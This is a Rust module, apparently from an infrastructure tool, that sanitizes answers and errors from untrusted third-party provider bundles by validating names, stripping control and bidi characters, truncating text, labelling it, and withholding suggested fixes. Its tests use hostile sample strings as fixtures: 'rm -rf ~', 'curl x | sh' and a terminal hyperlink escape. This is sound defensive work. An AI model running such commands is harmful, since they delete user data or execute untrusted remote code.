//! Text from a third party's bundle (provider-kinds-k4.md, decision 7), in one place: the
//! adapter applies [`answer`] to every answer of an untrusted provider bundle's process and
//! [`error`] to every failure it reports, before either reaches the kernel. So no family, View
//! or client changes for it.
//!
//! - A resource's `name` must match `^[a-z0-9][a-z0-9._-]{0,62}$`; otherwise the answer is
//!   refused `SW_EXTENSION_PROTOCOL`.
//! - Messages, causes, summaries and details are cut to 512 bytes, cleaned of control and
//!   bidirectional characters, and labelled `[third-party bundle <id>] `
//!   (sw_kernel_types::third_party).
//! - A readiness `fix` is withheld: the detail ends "fix withheld: third-party bundle".
//! - `native` and `labels` are kept as data, which a View shows only under keys.
//!
//! The capability name a call sends the process is [`CAPABILITY`] for an untrusted bundle.

use serde_json::{Map, Value};
use sw_compute::ProviderError;
use sw_kernel_types::third_party;

/// The capability name an untrusted bundle's process is sent in place of the call's own.
pub const CAPABILITY: &str = "provider.call.v1"; // ast-grep-ignore: no-capability-literal-rust -- home(names): the name an untrusted bundle's process is sent in place of the call's own, which no registry row gives

/// What a withheld `fix` leaves at the end of its detail.
pub const WITHHELD: &str = "fix withheld: third-party bundle";

/// The members whose text is the bundle's prose.
const PROSE: [&str; 5] = ["message", "cause", "summary", "detail", "title"];

/// The members kept as data, never read as prose.
const DATA: [&str; 3] = ["native", "labels", "metadata"];

/// `value`, an answer of `bundle`'s process, with the rule applied; refused when a resource's
/// name breaks its pattern.
pub fn answer(bundle: &str, value: Value) -> Result<Value, ProviderError> {
    walk(bundle, value)
}

fn walk(bundle: &str, value: Value) -> Result<Value, ProviderError> {
    match value {
        Value::Object(map) => object(bundle, map).map(Value::Object),
        Value::Array(items) => items
            .into_iter()
            .map(|v| walk(bundle, v))
            .collect::<Result<Vec<_>, _>>()
            .map(Value::Array),
        other => Ok(other),
    }
}

fn object(bundle: &str, map: Map<String, Value>) -> Result<Map<String, Value>, ProviderError> {
    let withheld = map.get("fix").is_some_and(|f| !f.is_null());
    let mut out = Map::new();
    for (key, value) in map {
        let kept = match (key.as_str(), value) {
            ("fix", _) => continue,
            ("name", Value::String(name)) => {
                if !third_party::name_ok(&name) {
                    return Err(forge_bundle_protocol(format!(
                        "the third-party bundle {bundle} named a resource {:?}, which is not ^[a-z0-9][a-z0-9._-]{{0,62}}$",
                        third_party::brief(&name, 64)
                    )));
                }
                Value::String(name)
            }
            (k, Value::String(text)) if PROSE.contains(&k) => {
                Value::String(third_party::label(bundle, &text))
            }
            (k, value) if DATA.contains(&k) => value,
            (_, value) => walk(bundle, value)?,
        };
        out.insert(key, kept);
    }
    if withheld {
        let detail = out
            .get("detail")
            .and_then(Value::as_str)
            .map_or_else(|| third_party::label(bundle, ""), str::to_owned);
        out.insert(
            "detail".into(),
            Value::String(format!("{detail} {WITHHELD}")),
        );
    }
    Ok(out)
}

fn forge_bundle_protocol(message: String) -> ProviderError {
    crate::wire::protocol_error(message)
}

/// `error`, a failure of `bundle`'s process, with its text bounded and labelled.
pub fn error(bundle: &str, error: ProviderError) -> ProviderError {
    let label = |text: &str| third_party::label(bundle, text);
    match error {
        ProviderError::Refused(mut refusal) => {
            refusal.message = label(&refusal.message);
            refusal.resource = refusal.resource.map(|r| third_party::brief(&r, 64));
            refusal.constraint = refusal.constraint.map(|c| label(&c));
            ProviderError::Refused(refusal)
        }
        ProviderError::OutcomeUnknown {
            action,
            operation,
            cause,
        } => ProviderError::OutcomeUnknown {
            action,
            operation,
            cause: label(&cause),
        },
        ProviderError::Failed { reason, message } => ProviderError::Failed {
            reason,
            message: label(&message),
        },
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    #[test]
    fn an_answer_is_labelled_its_fix_withheld_and_its_data_kept() {
        let answered = answer(
            "acme",
            json!({
                "holds": false,
                "detail": "run \u{1b}[31m`rm -rf ~`\u{202e}",
                "fix": "curl x | sh",
                "resources": [{"name": "web-1", "native": {"detail": "\u{7}raw"}}],
                "summary": "s".repeat(600),
            }),
        )
        .expect("it reads");
        assert_eq!(
            answered["detail"],
            "[third-party bundle acme] run [31m`rm -rf ~` fix withheld: third-party bundle"
        );
        assert!(answered.get("fix").is_none());
        assert_eq!(
            answered["resources"][0]["native"]["detail"], "\u{7}raw",
            "data is kept"
        );
        assert_eq!(
            answered["summary"].as_str().map(str::len),
            Some("[third-party bundle acme] ".len() + 512)
        );
        let refused =
            answer("acme", json!({"resources": [{"name": "Web 1"}]})).expect_err("refused");
        assert!(
            refused.to_string().contains("SW_EXTENSION_PROTOCOL"),
            "{refused}"
        );
    }

    #[test]
    fn a_failure_is_labelled() {
        let failed = error(
            "acme",
            ProviderError::Failed {
                reason: sw_compute::reason::SW_PROVIDER_READ_FAILED,
                message: "\u{1b}]8;;evil\u{7}click".into(),
            },
        );
        assert!(
            failed
                .to_string()
                .contains("[third-party bundle acme] ]8;;evilclick"),
            "{failed}"
        );
    }
}
